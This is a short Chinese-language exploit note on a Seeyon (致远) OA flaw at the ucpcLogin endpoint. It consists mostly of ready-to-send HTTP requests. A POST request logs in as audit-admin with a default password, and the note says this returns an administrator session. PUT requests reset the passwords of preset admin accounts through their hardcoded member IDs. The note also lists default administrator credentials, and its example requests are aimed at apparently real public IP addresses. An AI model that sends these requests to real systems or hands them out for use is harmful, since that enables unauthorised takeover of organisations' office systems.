## 致远OA-ucpcLogin密码重置漏洞

>返回的jsessionid是管理员session，可以直接用

```
POST /seeyon/rest/authentication/ucpcLogin HTTP/1.1
Host: 59.50.39.140:8089
Content-Length: 71
Content-Type: application/x-www-form-urlencoded
Accept-Encoding: gzip
Connection: close

UserAgentFrom=xx&login_username=audit-admin&login_password=seeyon123456
```

![](images/CleanShot2024-09-21at19.43.24@2x.png)

>可利用的默认用户和密码

```
系统管理员：system/system  
集团管理员(A8-v5集团版) group-admin/123456  
单位管理员(A8-V5企业版) admin1/admin123456  
审计管理员(所有版本) audit-admin/seeyon123456
```

>或发送put请求修改系统存在的默认账号密码，会将密码改为share.do或genericController.do


```
/**
     * 系统管理员预置ID
     * @deprecated 角色角色化后，废弃不再使用
     */
    public static final Long SYSTEM_ADMIN_ID = -7273032013234748168L;
    /**
     * 审计管理员预置ID
     * @deprecated 角色角色化后，废弃不再使用，8.1后可能删除
     */
    public static final Long AUDIT_ADMIN_ID = -4401606663639775639L;
    /**
     * 集团管理员预置ID
     * @deprecated 角色角色化后，废弃不再使用，8.1后可能删除
     */
    public static final Long GROUP_ADMIN_ID = 5725175934914479521L;


seeyon-guest -6964000252392685202
system -7273032013234748168
audit-admin -4401606663639775639
group-admin 5725175934914479521
```

![](images/CleanShot2024-09-21at19.45.16@2x.png)

```
PUT /seeyon/rest/orgMember/-4401606663639775639/password/share.do HTTP/1.1
Host: 120.196.182.12:8181
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.6261.95 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: close
```

```
PUT /seeyon/rest/orgMember/-4401606663639775639/password/genericController.do HTTP/1.1
Host: 120.196.182.12:8181
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.6261.95 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: close
```

